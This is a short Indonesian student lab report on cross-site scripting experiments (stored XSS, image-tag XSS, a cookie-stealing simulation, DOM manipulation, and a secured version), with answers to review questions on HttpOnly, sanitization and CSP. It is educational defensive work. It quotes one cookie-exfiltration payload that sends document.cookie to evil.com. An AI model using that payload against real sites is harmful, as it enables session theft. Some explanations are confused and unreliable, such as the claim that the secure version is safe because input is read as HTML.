Nama : Chelsi Enatalia
NIM : 2482030
Eksperimen 1: Stored XSS Attacked
Yang terjadi muncul tulisan “hacker”

Eksperimen 2: Image Tag XSS
Yang terjadi muncul tulisan “hacker” dan logo image

Eksperimen 3: Cookie Stealing Simulation
Cookie yang muncul adalah “hacker” dengan logo image
Refleksi : Jika attacker mengganti alert()dengan fetch('https://evil.com?cookie=' + document.cookie), maka yang terjadi adalah muncul “hacker” dengan logo image.

Eksperimen 4: DOM manipulation
Yang berubah di halaman yaitu background berubah jadi merah.

Eksperimen 5: Versi Secure
Saat dicoba semua playload dari ekperimen 1-4 gak ada yang berhasil. Yang berbeda adalah dibawah kata “hacker” muncul kode yang dimasukkan di komentar.

Eksperimen 6: Bandingkan Kode
Versi Secure tidak vurnerable terhadap XSS karena Input user dibaca sebagai HTML. Kalau user nulis <script>, kodenya bisa jalan. 
1.	**Mengapa <img onerror> bisa menjalankan JavaScript?** 
Karena onerror adalah event JavaScript yang otomatis jalan saat gambar gagal dimuat.
2.	**Apa perbedaan antara Stored XSS dan Reflected XSS dari perspektif attacker?** 
Stored XSS disimpan di server (lebih berbahaya, korban banyak), Reflected XSS langsung lewat URL/response (butuh interaksi korban).
3.	**Mengapa HttpOnly cookie penting dalam konteks XSS?** 
HttpOnly mencegah JavaScript membaca cookie, jadi session tidak bisa dicuri lewat XSS.
4.	**Jika kamu perlu menampilkan rich text (dengan formatting), bagaimana caranya agar tetap aman?** 
Sanitasi HTML (hapus tag/atribut berbahaya) atau pakai library sanitizer.
5.	**Apa kegunaan Content Security Policy (CSP) header?**
CSP membatasi sumber script, jadi mencegah script berbahaya dijalankan.

